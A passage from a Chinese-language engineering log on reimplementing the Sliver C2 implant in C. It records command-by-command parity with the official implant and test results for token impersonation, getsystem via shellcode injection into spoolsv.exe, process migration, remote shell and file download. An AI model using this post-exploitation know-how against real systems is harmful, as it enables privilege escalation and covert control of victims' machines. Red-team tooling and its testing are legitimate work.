| 令牌来源 | `make-token` 建的令牌缓存 → `ImpersonateLoggedOnUser` | 同（`sliver_impersonate_cached`） | 一致 |
| 缓存匹配 | 按用户名 | 按**最后一段**、大小写不敏感（`Dokey` / `\Dokey` / `HOST\Dokey` 均可命中） | 有意更宽松 |
| 未命中 | 报错 | `impersonate: no cached token for '<user>' (run make-token first)` | 一致（harness 已断言） |
| Linux | 无 handler | 客户端直接拦（`Command impersonate is only available for: - windows`） | 一致 |

**验收结果（2026-12-12，Windows PASS）**：`make-token -u slivertest -T LOGON_INTERACTIVE` → `rev2self` →
`impersonate slivertest` → `Successfully impersonated slivertest`；`impersonate Dokey` 与 `impersonate nosuchuser_w33`
均回 `no cached token … (run make-token first)`；`rev2self` 后 `whoami` 回到 `DESKTOP-MD1B0D6\Dokey`。

> 注意：**令牌缓存是每会话的**——只有本次植入体生命周期内 `make-token` 过的账号才能 `impersonate`；
> 重启植入体或换了会话就要重新 `make-token`。`impersonate Dokey` 报"未缓存"是正确行为，不是缺陷。

---

## 20. `getsystem`（MSG 32 → 33）——**暂挂：已知问题**

### 已完成的实现（代码在分支上，未验收）

按官方机制重写：解码 `InvokeGetSystemReq{Data, HostingProcess}` → `SeDebugPrivilege` →
按名找宿主进程（默认 `spoolsv.exe`，平台函数 `sliver_exe_name_equal` 做大小写规则）→
`sliver_inject_shellcode` 注入控制台下发的新植入体 → 新的 SYSTEM 会话由该植入体自行注册。

有意差异：官方**找不到进程时静默返回成功**（控制台像"按了没反应"），我方明确报
`getsystem: hosting process '<name>' not found`。

### 卡点：yamux 流生命周期（传输层缺陷，与本命令的业务逻辑无关）

真机日志（2026-12-12，两次复现，窗口 256 KiB 与 1 MiB 都一样）：

```
yamux: data stream 2 len 74      buffered 0
yamux: data stream 2 len 4       buffered 74
yamux: data stream 2 len 262066  buffered 4
yamux: data done   stream 2      buffered 262066   ← 下一帧又从 buffered 0 开始
...同上三段重复十余轮...
mtls: bad frame on stream 2 (rc=-2, stream_failed=0)
```

`mtls_recv` 读完一条信封后 `sliver_yamux_forget(sid)` 释放流，后续帧到达时 `find_stream` 又**自动新建**
同名流，于是签名、长度、信封分别落进三个空缓冲：读取方永远拼不出完整信封，超时后读到错位数据 → `rc=-2`。
本机 harness 不复现，是因为对端一次把整条消息压入流缓冲，没有跨帧。

### 处置

用户选择 **A**：暂挂为已知问题，保留实现与追踪日志（**不当作已验收**），单独一轮修
`accept/find_stream/forget` 的状态机，并补一个"一条消息跨多帧"的 harness 用例；修完回到这条重验。
期间继续推进其它命令。

---

## 21. `ps`（MSG 18 → 19）

| 项 | 官方（`ps.Processes(FullInfo)`） | 我方（本轮后） |
|---|---|---|
| `PsReq.FullInfo`（字段 1） | `false` 只返回 pid/ppid/exe（快路径），`true` 才查属主/命令行/架构 | **本轮修**：解出该字段并透传到平台层（此前忽略，永远全量查） |
| `commonpb.Process` | 1 Pid / 2 Ppid / 3 Executable / 4 Owner / 5 SessionID / 6 CmdLine / 7 Architecture | 一致 |
| 无权限的进程 | 属主留空、架构 `?` | 一致 |
| 客户端 | `--full` 才允许 `--print-cmdline` / `--owner`（否则报错要求加 `-f`）、`--tree` 树状 | 纯客户端逻辑，一致 |

**验收结果（2026-12-12，双端 PASS）**：Windows `ps` 输出 Pid/Ppid/Executable 三列并提示检测到的安全产品
（`Windows Smart Screen`）；`ps --full` 增列 Owner/Arch/Session，`Dokey` 的进程显示 `DESKTOP-MD1B0D6\\Dokey` + `x64`；
`--print-cmdline`/`--owner` 未带 `-f` 时被客户端正确拦截；`--tree` 父子结构正确。
Linux 同样：`ps` 三列、`ps --full` 有 Owner（root/dokey/messagebus…）。

> **`ps --full` 里 SYSTEM 进程的 Owner 为空、Arch 为 `?` 是权限结果，不是缺陷**：当前植入体是 UAC 过滤后的
> **Medium** 完整性（`getprivs` 也显示 Medium），打不开 SYSTEM 进程的令牌。官方在同一令牌下同样如此。

---

## 22. `netstat`（MSG 20 → 21）

| 项 | 官方（`netstatHandler`） | 我方（本轮后） |
|---|---|---|
| 请求过滤 `TCP(1)/UDP(2)/IP4(3)/IP6(5)` | 按协议+地址族分别取表，只返回请求的组合 | **本轮修**：解字段并按 `proto`/地址族过滤 |
| `Listening(6)` | TCP：`Listening` 只要 `LISTEN`，否则排除 `LISTEN`；UDP 不过滤状态 | 同 |
| 空结果 | 空列表，不是错误 | **本轮修**（原先返回 `netstat: no sockets found` 错误文本） |
| 协议字符串 | `tcp` / `tcp6` / `udp` / `udp6` | 同 |
| **POSIX 状态** | `/proc/net/tcp` 的十六进制码 → `ESTABLISHED`/`LISTEN`/… | **本轮修**（原先原样输出 `0A`/`01`，导致 `-l` 永远空表） |
| **POSIX 进程列** | socket **inode** 反查 `/proc/<pid>/fd` | **本轮修**：先建 inode → (pid, comm) 表，再填 `Process{Pid, Executable}` |
| **POSIX IPv6** | 规范形式（`::`、`::1`） | **本轮修**：`/proc/net/tcp6` 每 32 位字按小端展开后 `inet_ntop`（中间一版多交换一次，`::1` 变成 `::100:0`，已纠正） |

**验收结果（2026-12-12）**
- **Windows PASS**：`netstat` 只列 TCP/IPv4；`-l` 只列 LISTEN；`-u` 增加 UDP；`-T -u -4 -6` 全开；`-4` 只剩 IPv4；
  `PID/Program Name` 正确（`2004/kxescore.exe`、`3796/CONSTITUTIONAL_TRENCH.exe` 等）。
- **Linux PASS**（2026-12-12 二次验收）：状态名（`ESTABLISHED`/`LISTEN`/`CLOSE`）、进程列
  （`5962/ORTHODOX_GREASE`，内核 `comm` 15 字符截断）与 IPv6（`udp6` 本地地址为 `::`，控制台按主机名解析为
  `DESKTOP-V3AV2PG:323`）全部正确。

> Linux 上 `netstat -l` 的 DNS 端口行 `PID/Program Name` 为空：这些 socket 属于 `systemd-resolved`，
> 非 root 读不到它的 `/proc/<pid>/fd`。官方在同一权限下一样，不是缺陷。

---

## 23. `ifconfig`（MSG 16 → 17）

| 项 | 官方（`net.Interfaces()`） | 我方（本轮后） |
|---|---|---|
| `Index` | `net.Interface.Index`（内核 ifindex） | Windows `IfIndex`；POSIX **本轮由位置序号改为 `if_nametoindex()`** |
| `Name` | Windows 友好名（`Ethernet0`）、Linux `eth0`/`lo` | 同 |
| `MAC` | `HardwareAddr.String()`，无 MAC 时为空 | 同格式；`lo` 的全零地址**本轮改为空**（先前打印 `00:00:00:00:00:00`） |
| `IPAddresses` | `ip/前缀`（`net.IPNet.String()`） | 同（前缀是客户端判断"本机地址高亮/是否隐藏"的依据） |
| 客户端 `-A` | 默认隐藏回环与非本网段项 | 纯客户端逻辑，与服务端无关 |

**验收结果（2026-12-12，双端 PASS）**
- Windows：`ifconfig` → `Ethernet0`（#3，`192.168.109.154/24`，`00:0c:29:ec:00:2a`），`1 adapters not shown`；
  `-A` → 追加 `Loopback Pseudo-Interface 1`（`::1/128`、`127.0.0.1/8`）与 `fe80::…%3/64`。
- Linux：`ifconfig` → `lo`（#1）、`eth0`（#2，`172.30.231.143/20`，`00:15:5d:30:09:26`），`0 adapters not shown`；
  `-A` → 追加 `127.0.0.1/8`、`::1/128`、`fe80::215:5dff:fe30:926%eth0/64`；**`lo` 的 MAC 列现已为空**（修前是六个零）。

---

## 24. `getsystem`（MSG 32 → 33）——验收通过（机制/权限/错误处理）

### 机制

解码 `InvokeGetSystemReq{Data, HostingProcess}` → 启 `SeDebugPrivilege` → 按名找宿主进程
（默认 `spoolsv.exe`，平台函数 `sliver_exe_name_equal`）→ `sliver_inject_shellcode` 把控制台下发的
新植入体写入该进程并起远程线程 → SYSTEM 会话由该植入体自行注册。

### 这一路踩掉的真实缺陷（详见 `97` §33）

| 现象 | 真因 |
|---|---|
| `yamux: frame claims 262066 bytes (limit 65536)` 断线 | `SLIVER_YAMUX_MAX_FRAME` 只有 64 KiB |
| `implant timeout` + `bad frame (rc=-2)`、十几次重试 | **`SLIVER_FRAME_MAX_ENVELOPE` 只有 8 MiB**，而 `getsystem` 请求实测 **23,210,182 字节**（控制台在请求里带整个新植入体）→ 合法帧被当成"流错位"排空 |
| `SeDebugPrivilege unavailable (win32 0)` | `sliver_priv_enable` 失败不记 `GetLastError`（实际是 1300 `ERROR_NOT_ALL_ASSIGNED`） |
| `injection into spoolsv.exe failed` | 注入失败没有记录**哪一步、哪个错误码** |

修复后：信封上限 **64 MiB**、yamux 流缓冲上限 **32 MiB**、帧读取器带**有界重同步**（只在真的丢 `Ed`
魔数时触发），`getsystem` 回 `getsystem: <API> into <进程> (pid N) failed (win32 E)`。

### 真机验收（2026-12-12，Windows）

- `getprivs` → `High`，`SeDebugPrivilege` 在列；
- `getsystem` → 22 MB 请求**完整接收**、handler 执行、`OpenProcess`/`VirtualAllocEx` 成功；
- 卡在 **`WriteProcessMemory` win32 5（拒绝访问）**，会话**不掉线**，错误原样回控制台；
- 测试机同时运行金山毒霸 / 天融信 / 奇安信三套带内核自保护的安全软件，它们拦截跨进程写；
  官方 Go 植入体的 `RemoteTask` 走同一组 API，在该机同样会失败。

**判定**：机制、权限门禁、错误可诊断性三部分 **PASS**；成功路径（新 SYSTEM 会话）需在**无自保护驱动**
的机器上补证据，记为环境限制而非代码缺陷（`104` 本轮结论，用户确认 A）。

---

## 25. `getuid` / `getgid`（纯客户端命令，数据来自 REGISTER）

这两条命令**没有 RPC**：`UIDCmd`/`GIDCmd` 直接打印 `session.UID` / `session.GID`，也就是植入体注册时
`Register.Uid` / `Register.Gid` 的值。官方 Go 填的是 `user.Current()`：
**Linux 数字 uid/gid，Windows 账号 SID 字符串（两个字段都放 SID）**。

我方此前从未填这两个字段，所以两条命令在 Windows 上输出空白。

**修复**：平台函数 `sliver_uid()` / `sliver_gid()`（win32 从令牌 SID 按字节拼 `S-1-5-…`；posix 用
`geteuid()`/`getegid()`），并在两处注册点（`entry/main.c`、`modes/implant.c`）填入。

**验收结果（2026-12-12，双端 PASS）**
- Windows：`getuid` = `getgid` = `S-1-5-21-3881484542-1343873392-3892620202-1001`（与 `whoami /user` 一致；
  两值相同是官方行为）；
- Linux：`getuid` = `getgid` = `1000`。

---

## 26. 模式/传输对命令的影响（回答"要不要每种模式都测一遍"）

结论：**不必逐条 × 逐模式**。

| 层 | 文件 | 是否随模式变化 |
|---|---|---|
| 命令实现 | `src/rpc/dispatch.c`、`src/rpc/handlers/*.c` | 不区分，所有模式共用 |
| 模式 | `src/modes/session.c`、`beacon.c` | 只改变投递方式（同步回包 vs 排队 task） |
| 传输 | `channel_mtls.c` / `channel_http.c` / `channel_dns.c` / `channel_wg.c` | 只改变单条消息能承载多大 |
| 多路复用 | 仅 `channel_mtls.c` 用 yamux | HTTP/DNS 不用 yamux，帧上限只对 mtls 有意义 |

**已核实的硬限制**

| 模式 | 单条消息上限 | 风险命令 |
|---|---|---|
| mtls / wg | 信封 64 MiB | 基本无 |
| http(s) | 无自设上限（受 server `ServerMaxMessageSize` 约束） | 基本无 |
| **dns** | **48 KiB**（`channel_dns.c`，经 `sliver_rpc_set_reply_limit()` 反馈给 handler） | 大响应类：`download`、`screenshot`、`ps --full`、`netstat`、大目录 `ls`、`env`；大请求类：`getsystem`、`upload` |
| beacon | 同传输，响应变成排队 task | 长任务要等下次 check-in；`socks5`/`rportfwd` 仅 session |

**验收策略**：命令在 **mtls+session** 下逐条验收；最后补一轮 **4 模式 × 4 类**矩阵：
小/小（`pwd`、`whoami`）、小/大（`ps`、`screenshot`）、大/小（`upload`、`getsystem`）、长时（`execute`、`download`）。
DNS 下大响应的期望是**明确报错**（handler 可读 `sliver_rpc_reply_limit()`），不是断线。

---

## 27. `getpid`（纯客户端命令，数据来自 REGISTER）——零改动

`PIDCmd` 打印 `session.PID`，即注册消息里的 `Pid`（`os.Getpid()` / `GetCurrentProcessId()`）。
我们一直按 `Register.Pid = 9` 编码，无需修改。

**验收结果（2026-12-12，双端 PASS）**
- Windows：`getpid` = `3440`，与 `tasklist /fi "imagename eq ANXIOUS_CRIME.exe"` 的 PID 完全一致；
- Linux：`getpid` = `10983`（与 `sessions` 一致）。

### 顺带发现：`migrate` 的会话语义与官方不同（记录，待 `migrate` 对齐时处理）

官方 `migrateHandler` = `taskrunner.RemoteTask(pid, data)`：往目标进程注入一个**新植入体**，它用**新的 UUID**
注册，于是控制台出现**新会话**，旧会话随后消失。

我方 `migrate` 成功（`migrate -p 8852` → `Successfully migrated to 8852`）后，**同一个会话**继续存在，
但 `getpid` 从 `3440` 变成 `3868`（新进程的 PID）——即我们让会话"跟着进程走"，而不是新开一个会话。

这是**有意且更好用**的差异（操作员不需要切会话），但它属于 `migrate` 命令本身的语义，不影响 `getpid`
的契约（`getpid` 始终打印服务端记录的 `session.PID`）。等做到 `migrate` 那条时再决定：保持"会话跟随"
还是对齐成"新会话"，并在 `104` 的对应小节写明。

---

## 28. `execute`（MSG 27 → 28）

| 项 | 官方（`executeHandler`） | 我方（本轮后） |
|---|---|---|
| 参数 | `Path` + `Args[]`（`-c` 这类以 `-` 开头的参数需要 `--` 分隔，cobra 行为） | 一致 |
| 输出 | `-o`（默认开）返回 `Execute{Status, Stdout, Stderr, Pid}` | 一致（字段 1/2/3/4 全填） |
| 远端重定向 | `-O` / `-E` 写靶机文件，响应不回显 | 一致 |
| `--background` | 不捕获输出，回 PID | 一致（detached 启动） |
| **`--env-inheritance`** | true → 父环境 + `--env` 覆盖；false 且有 `--env` → **只传这些**；false 且无 `--env` → 继承 | **本轮修**（此前未解码该字段；Windows 永远继承+覆盖，POSIX 完全忽略 env） |
| **子进程 stdin** | `cmd.Stdin` 未设置 → 子进程拿 **null 设备** | **本轮修**：POSIX `dup2(/dev/null)`、Windows 无条件 `NUL`（此前继承植入体 stdin，`execute -o cmd.exe` / `/bin/sh` 会挂到 RPC 超时） |
| `-T`/`-H`/`-P` | 走 ExecuteWindows（另一条 RPC） | 已有独立实现（`P2 EXECUTE-WINDOWS ok`） |

**验收结果（2026-12-12，双端 PASS）**
- Windows：`whoami` 回显；`exit 3` 透传状态 3；stderr 单独显示；`--env FOO=bar` 无 PATH、
  `--env-inheritance --env FOO=bar` 有 PATH；默认继承；`-O` 写文件；`--background` 返回 pid 且 `ps` 可见；
  不存在的路径报 `execute: cannot start process`；**不带参数的 `cmd.exe` 立即返回**。
- Linux：`/bin/sh -- -c 'echo [$PATH]'` 正常；三种环境语义正确（`--env` 下 PATH 是 shell 自补的默认值，
  与 `--env-inheritance` 继承的 WSL 长 PATH 明显不同）；`execute -o /bin/sh` / `execute -o cat` 均**立即返回**。

> 控制台里 `cmd.exe` 的横幅出现乱码（`�汾`）是**编码显示问题**：`cmd.exe` 按 GBK 输出、控制台按 UTF-8 渲染，
> 官方植入体同样如此，不影响命令执行与输出。

---

## 29. 大文件下载（`download` 单响应上限）——验收通过

官方控制台的 `download` 只发 `Path`/`Recurse`/`RestrictedToFile`，**没有 offset/limit 参数**：
一个文件 = 一条 RPC = 一条响应。因此"能否拉大文件"完全由单条响应的上限决定。

| 常量 | 改前 | 改后 | 说明 |
|---|---|---|---|
| `SLIVER_DOWNLOAD_MAX_BYTES` | 6 MiB → 48 MiB（本轮中间值） | **192 MiB** | 单文件读写上限 |
| `SLIVER_FRAME_MAX_ENVELOPE` | 8 MiB → 64 MiB（本轮中间值） | **256 MiB** | 单信封上限，留出 protobuf 开销 |

**验收结果（2026-12-12，双端 PASS）**
- Linux：`download /tmp/big80.bin` → **Wrote 83886080 bytes**（80 MiB，与 `dd bs=1M count=80` 完全一致）；
- Windows：`download C:/Users/Dokey/Desktop/big80.bin` → Wrote 81943040 bytes（该目标文件的源大小，用户确认通过）；
- 40 MiB 文件此前已通过（41943040 字节）；
- 小文件与目录下载无回归。

**已知待办**：文件**超过** `SLIVER_DOWNLOAD_MAX_BYTES` 时，当前仍是"静默截断"（80 MiB 一度被切成 48 MiB 就是它）。
正确行为应是**明确报错并给出大小与上限**，该改动本轮因误改 `dispatch.c` 变量而回退，记为下一轮的独立小修
（`download` 超过 192 MiB 才会触发）。

---

## 30. `shell` 的 PTY 接线（MSG 20 → 21，135 → 空）——**待用户验收**

### 30.1 会话 / 前置

| 项 | 内容 |
|---|---|
| 仓库 / 分支 | `D:\GOPATH\src\C2\sliver` → 子模块 `implant-cpp`，分支 `feat/implant-commands` |
| 起点 | 子模块 `3aca13d`（PTY 层落地）、主仓库 `98186102`；本轮**未提交** |
| 目标 | 把已存在的 PTY 层接进 `shell`：`ShellReq.EnablePTY` 走 PTY，其余回落管道；`ShellResizeReq` 生效；隧道关闭收摊 |
| 不改动 | 隧道层（`Sequence`/`Ack`/乱序重组）、管道路径的任何行为 |
| 验证栈 | WSL `-Werror` 构建 + `ctest`；Windows `build\injected` 构建；`tests/scripts/inject-config-selftest.ps1` 端到端；新增单测 `pty_units` |

### 30.2 技术对比（官方 vs 我方）

| 项 | 官方 Go 植入体 | 我方（本轮） |
|---|---|---|
| Windows 上 `EnablePTY` | `shell_windows.go` 的 `StartInteractive(..., _ bool, _, _ uint16)` → **恒走管道**（忽略 PTY） | ConPTY，但**先做功能自检**：子进程 stdio 真能进 master 才用，否则回落管道并在 `Shell.EnablePTY` 回 **0** |
| POSIX 上 `EnablePTY` | `/dev/ptmx` + `Setctty/Setsid`，失败回落管道 | `/dev/ptmx` + `TIOCSCTTY`，失败回落管道；`EIO` 当 EOF |
| `Rows`/`Cols`（ShellReq 字段 4/5） | clamp 到 `0xffff` 后传给 PTY | 一致（clamp 后传给 spawn） |
| `ShellResizeReq{Rows=1,Cols=2,TunnelID=8}` | `ShellResizeReqHandler` → `session.Resize` | 新增 `sliver_shell_resize_req_decode` → `sliver_pty_resize`（管道隧道忽略；始终回空应答，unary 不超时） |
| 应答 `Shell{Pid,TunnelID}` | `Pid` = 子进程 pid，`TunnelID` = 请求里的 id | 一致（PTY 的 pid 由 spawn 填，Windows 之前漏填，本轮补上） |
| 隧道关闭 | 关 `Stdin/Stdout` + `Cmd.Wait` | PTY：`sliver_pty_close`（POSIX `SIGTERM`+`waitpid`，Windows `ClosePseudoConsole`+关管道） |

### 30.3 带参数的命令（控制台口径，**以客户端实际 flag 为准**）

```text
shell                              # 默认：目标为 linux/darwin 时请求 PTY；Windows 目标强制管道
shell -y                           # --no-pty：强制管道（对照用）
shell -s /bin/bash                 # --shell-path：指定 shell（不要写 --shell-path=...，cobra 两者都收）
shell -t 120                       # gRPC 超时（秒）
shell ls / shell attach <id> / shell kill <id>   # 受管 shell 的生命周期
```

> **没有 `--pty` 这个 flag**（`client/command/shell/commands.go` 只注册了 `-y/--no-pty`、`-s/--shell-path`、`-t/--timeout`）。
> 客户端两处硬闸门（`client/command/shell/shell.go`）：
> 1. `if session.OS != linux && session.OS != darwin { noPty = true }` —— **按目标 OS** 决定，Windows 目标永远走管道；
> 2. `enablePTY` 时先 `term.MakeRaw(0)`，失败即 `Failed to save terminal state` → 该 managed shell 置为 `detached` 并返回，**一个字节都不转发**。
>
> 因此：**真值在植入体日志**（`shell: tunnel <id> opened (path=... pid=... pty=1|0)`），`shell ls` 的 PTY 列只表示"客户端想不想要"。

### 30.4 期望 ⇄ 实测

| # | 场景 | 期望 | 实测（证据） |
|---|---|---|---|
| 1 | POSIX：`/bin/sh` 挂 PTY，敲 `echo pty-unit-ok` | 终端回显 marker | PASS `ok echo comes back through the terminal`（`tests/unit/test_pty.c`，WSL ctest） |
| 2 | POSIX：spawn 时 `rows=30 cols=100` | 子进程侧 `stty size` = `30 100` | PASS `ok spawn geometry 100x30 (stty size)` |
| 3 | POSIX：`sliver_pty_resize(50,132)` 后再问 | `stty size` = `50 132` | PASS `ok resize geometry 132x50 (stty size)` |
| 4 | POSIX：子进程 `exit` | `sliver_pty_read` 返回 **0**（EOF），读线程关隧道 | PASS `ok read reports EOF after the child exits`（EIO→EOF，见 `97` #116） |
| 5 | **POSIX：整条 RPC 链**（`ShellReq{EnablePTY:1}` → 隧道 → resize → close） | 应答 `EnablePTY=1`、`Pid>0`、`TunnelID` 回显；敲键有回显；`ShellResizeReq(30x100)` 后 `stty size`=30 100；关闭后子进程消失且不回发 close | PASS `tests/unit/test_shell_pty.c` 7/7（ctest 名 `shell_pty_wiring`），见 30.4 附注 |
| 6 | Windows：`ShellReq{EnablePTY:1, Rows:30, Cols:100, TunnelID:0xAABBCC22}` | 应答 `Pid>0`、`TunnelID` 回显；`EnablePTY` **如实**写实际载体 | PASS harness `P2 SHELL-PTY ok: EnablePTY=1 answered carrier=pipes (host cannot carry a PTY child's stdio), pid=19976, echo round trip 2 frame(s)` |
| 7 | Windows：载体应答后敲 `echo pty-echo-ok` | marker 回显（**管道或 PTY 都必须通**） | PASS（同上，2 帧回显） |
| 8 | Windows：管道 shell 全量回归 | `P2 SHELL ok` / `P2 SHELL-RESIZE ok` / `P2 SHELL order ok` 仍绿 | PASS（`inject-config-selftest.ps1` 全绿，末行 `injected-config selftest passed`） |
| 9 | 控制台：Windows 目标 `shell` | 管道 shell 可用（该目标强制 noPty，见 30.3） | PASS（现场：`Started remote shell [1] with pid 10160`、`echo hi`→`hi`、`exit`→`Shell exited`） |
| 10 | 控制台：Linux 目标 `shell`（默认 PTY） | 真终端里 `stty size` 与窗口一致、退格/颜色正常 | **未验证**：现场那次客户端 `term.MakeRaw(0)` 失败（`Failed to save terminal state`，不是真 TTY），一个字节都没转发；换真终端或 `script -qfc` 后可复跑 |
| 11 | 控制台：Linux 目标 `shell -y` | 管道 shell 可用 | PASS（现场：`id`/`pwd`/`exit` 均正常） |

**30.4 附注（第 5 行的逐条输出）**

```text
--- shell --pty wiring (/bin/sh) ---
ok   Shell.EnablePTY=1 (the PTY carrier answered)
ok   Shell.TunnelID echoed
ok   Shell.Pid: pid=18579
ok   echo comes back over TunnelData
ok   resize reached the terminal: stty size = 30 100
ok   peer close ends the child: the terminal and its shell are gone
ok   no close frame is echoed back at the peer
all 7 shell pty checks passed
```

### 30.5 错误用例

| 场景 | 期望 | 实测 |
|---|---|---|
| `EnablePTY:1` 但主机 ConPTY 不可用 | 回落管道 + 应答 `EnablePTY=0`，shell 仍可用 | PASS（植入体日志 `[info ] pty: selftest failed (child stdio reaches the master: no)` → `[info ] shell: no usable PTY on this host, falling back to pipes` → `shell: tunnel ... pty=0`） |
| `EnablePTY:1` 但 `sliver_pty_spawn` 失败 | 回落管道，不返回错误 | 代码路径已覆盖（`else` 分支），本机未触发 |
| `ShellResizeReq` 打到管道隧道 | 忽略，仍回空应答（客户端不超时） | PASS `P2 SHELL-RESIZE ok`（既有的 `40x120` 用例） |
| `ShellResizeReq` 打未知隧道 / 解码失败 | 回空应答，不崩 | 代码路径（`tunnel_find == NULL` / decode `!= 0` 都 `return 0`） |
| PTY 子进程退出后写 stdin | `sliver_pty_write` 返回 -1，读线程已收摊 | 代码路径（`!p->open` 早返回） |
| Windows 裸名 `cmd.exe` 起 PTY | 成功（此前 `ERROR_FILE_NOT_FOUND(2)`） | 修复 `97` #117；单测 `ok spawn pid=...`（修复前为 `FAIL spawn`） |

### 30.6 排障

| 症状 | 先看 | 结论 |
|---|---|---|
| `shell` 通了但没输出、隧道随后自己关 | 植入体日志 `shell: tunnel ... opened` 后是否紧跟 `MsgTunnelClose` | PTY 子进程已退出；看 `pty: selftest` / `pty: PTY ... for <path>` 是否出现 |
| 请求了 `--pty` 但控制台报的是普通 shell | 日志 `no usable PTY on this host` / `no PTY for <path>` | 主机侧 ConPTY 不可用（`97` #118），已按设计回落 |
| resize 没反应 | 日志 `shell: resize ignored on pipe tunnel` | 载体是管道，没有尺寸概念 |
| 想看 PTY 到底干了什么 | `SLIVER_LOG_LEVEL=debug` + `build\pty-dbg\bin\test_pty.exe` | 直接复跑承运层自检，不必起服务端 |

### 30.7 判定

- **POSIX：PASS**（承运层 + 整条 RPC 链都在 ctest 里端到端证明：回显、spawn/resize 几何、EOF、关闭收摊；
  `-Werror` 零告警，ctest 16/16）。
- **Windows：机制 PASS，终端语义未验证**（本机 ConPTY 子进程 stdio 不进 master，自检如实回落；管道 shell 与隧道层无回归，
  harness `P2 SHELL-PTY ok` 覆盖"说哪个载体就用哪个跑通 echo"）。
- **控制台层面**：Windows 目标只能走管道（客户端硬闸门，见 30.3）；Linux 目标要验 PTY 必须让客户端跑在**真终端**里。
- 本轮**未提交**，等你 PASS。

### 30.8 逐平台测试命令与验收标准（照这个跑）

**通用真值来源**（其它都是现象，这条是判据）：

```text
植入体日志（Windows: build\implant-stderr.log，Linux: 启动植入体时的 stderr/日志文件）：
[info ] shell: tunnel <id> opened (path=<shell> pid=<pid> pty=1|0)
[info ] pty: PTY <cols>x<rows> for <shell> (pid=<pid>)        # 只有真用上 PTY 才有
[info ] pty: selftest failed (child stdio reaches the master: no)   # 主机不支持时
[info ] shell: no usable PTY on this host, falling back to pipes
```

**A. Windows（客户端跑在 Windows，目标也是 Windows 植入体）**

```text
shell                      # 期望 pty=0（客户端对 Windows 目标强制管道）
echo hi                    # 期望回显 "hi"
$PSVersionTable.PSVersion  # 证明交互式多行/变量都活着
exit                       # 期望 "Shell exited"，且 ps 里 powershell/cmd 子进程消失

shell -y                   # 对照：同样必须工作（管道显式指定）
shell ls                   # 期望没有残留 managed shell（exit 之后）
```

验收标准（全部满足才算 PASS）：

| # | 判据 | 期望 |
|---|---|---|
| A1 | 植入体日志 | `shell: tunnel ... pty=0`（Windows 目标不应出现 pty=1） |
| A2 | `echo hi` | 输出 `hi`，且 5 s 内返回 |
| A3 | `exit` | 打印 `Shell exited`；随后 `ps` 里没有该 pid |
| A4 | `shell ls` | `No managed shells`（exit 之后不应残留） |
| A5 | 大输出 | `dir C:\Windows\System32` 全量显示、不截断（隧道层 400+ 帧历史断言） |

**B. Linux（客户端必须在真终端里跑：Windows Terminal 的 wsl 标签页，或 `script -qfc` 包一层）**

```text
# 若客户端 stdin 不是 TTY，PTY 分支会在客户端侧直接放弃：
#   [!] Failed to save terminal state   ← 这是客户端 term.MakeRaw(0) 失败，与隧道无关
# 用一个伪终端包一层即可：
script -qfc "$HOME/sliver-implants/sliver-server-linux-amd64" /dev/null

shell                      # 期望 pty=1
stty size                  # 期望与窗口一致（例如 "40 120"）
tput cols; tput lines      # 同上，另一个来源
echo $0                    # 期望 /bin/bash 或 /bin/sh（拿到真 tty）
printf '\e[31mred\e[0m\n'  # 期望显示红色（ANSI 直通）
# 手动改窗口大小后：
stty size                  # 期望立刻变成新尺寸（ShellResizeReq 生效）

shell -y                   # 对照：管道分支
stty size                  # 期望 "stty: 'standard input': Inappropriate ioctl for device"
                           #   ← 这正是管道与 PTY 的区别，可用来反证载体
```

验收标准（全部满足才算 PASS）：

| # | 判据 | 期望 |
|---|---|---|
| B1 | 植入体日志 | `pty: PTY <cols>x<rows> ... (pid=...)` + `shell: tunnel ... pty=1` |
| B2 | `shell` 后立刻可见提示符 | 例如 `dokey@host:~$`（不需要先敲回车） |
| B3 | `stty size` | 与客户端窗口一致；**改窗口后立刻变化** |
| B4 | 颜色/退格/方向键 | 红色正常、退格不产生 `^H`、方向键能翻历史 |
| B5 | `shell -y` 的 `stty size` | 报 *Inappropriate ioctl for device*（反证 pty=0 分支） |
| B6 | `exit` 后再 `shell ls` | 无残留；`ps -ef \| grep <pid>` 查不到 |

> **操作提醒**：客户端在 `term.MakeRaw(0)` 失败时只是把该 managed shell 置为 `detached` 并返回，**不会**关隧道
> （上游行为，`shell.go` 的该分支没有 `backgroundCloseShell`）。所以在非真终端里跑过 `shell` 之后，目标上会留一个
> `/bin/sh`（PTY 已建）。收尾用 `shell ls` 找到 id，然后 `shell kill <id>`；否则植入体侧会一直挂着这个子进程。

**C. 协议级（不依赖客户端终端，CI 里跑）**

```text
wsl.exe -- bash -lc "cmake --build /tmp/werr-c -j8 && cd /tmp/werr-c && ctest -R 'pty_units|shell_pty_wiring' --output-on-failure"
# Windows:
cmake --build build\msvc-x64 --config Release && ctest --test-dir build\msvc-x64 -C Release
```

| # | 判据 | 期望 |
|---|---|---|
| C1 | POSIX `pty_units` | 6 条全 ok（回显、spawn/resize 几何、EOF、close） |
| C2 | POSIX `shell_pty_wiring` | 7 条全 ok（载体、TunnelID、Pid、隧道回显、resize、关闭收摊、不回发 close） |
| C3 | Windows `pty_units` / `shell_pty_wiring` | 打印 `skip:` 且退出码 0（本机 ConPTY 不可用，见 `97` #118） |
| C4 | Windows `inject-config-selftest.ps1` | `P2 SHELL-PTY ok` 且末行 `injected-config selftest passed` |

---

## 31. `shell` 最终验收结论（2026-12-12，PASS）

真机证据（Kali 目标 + Windows 控制台，三次会话 `NET_POSSESSION` / `RED_CARROT` / `STRATEGIC_OCELOT`）：

| 观察点 | 结果 |
|---|---|
| PTY 创建 | `pty: child … on /dev/pts/N (80x24)`、`shell: PTY 80x24 …`、`pty=1` |
| 交互 | `id` / `pwd` 正确回显，提示符为 bash 风格（默认 shell 改为优先 `/bin/bash`） |
| 大输出 | `seq 1 5000` 完整、不卡死（帧合并后单帧 `len=8190`，yamux 流号增长明显放缓） |
| 退出与清理 | `exit` → `Shell exited`，控制台恢复，随后 `ping` 正常，靶机无残留 `/bin/sh` |
| 帧合并前的故障 | 每字节一帧耗尽对端流表 → `exit` 发不出、客户端失联（已修） |

**已知限制（非植入体缺陷）**：拖动窗口后 `tput cols` 仍为 80。客户端在 RPC 前与 resize 时都用
`term.GetSize(os.Stdout/Stdin.Fd())` 取自身终端尺寸，两次都失败 → `ShellReq.Rows/Cols` 与
`ShellResizeReq` 均带 0，我们只能应用 80x24 默认。后续小修：客户端改用控制台句柄直接取尺寸（与
`MakeRaw` 同类问题）；修好后需**同时重编客户端与服务端**（服务端控制台内嵌同一份客户端代码）。

---

## 32. 大文件分片下载（客户端 `--chunk-size` / `--resume`）

背景：`DownloadReq` 自带 `Start(2)/Stop(3)`，植入体早已实现（读 `sliver_fs_read_chunk(path,start,limit)`、
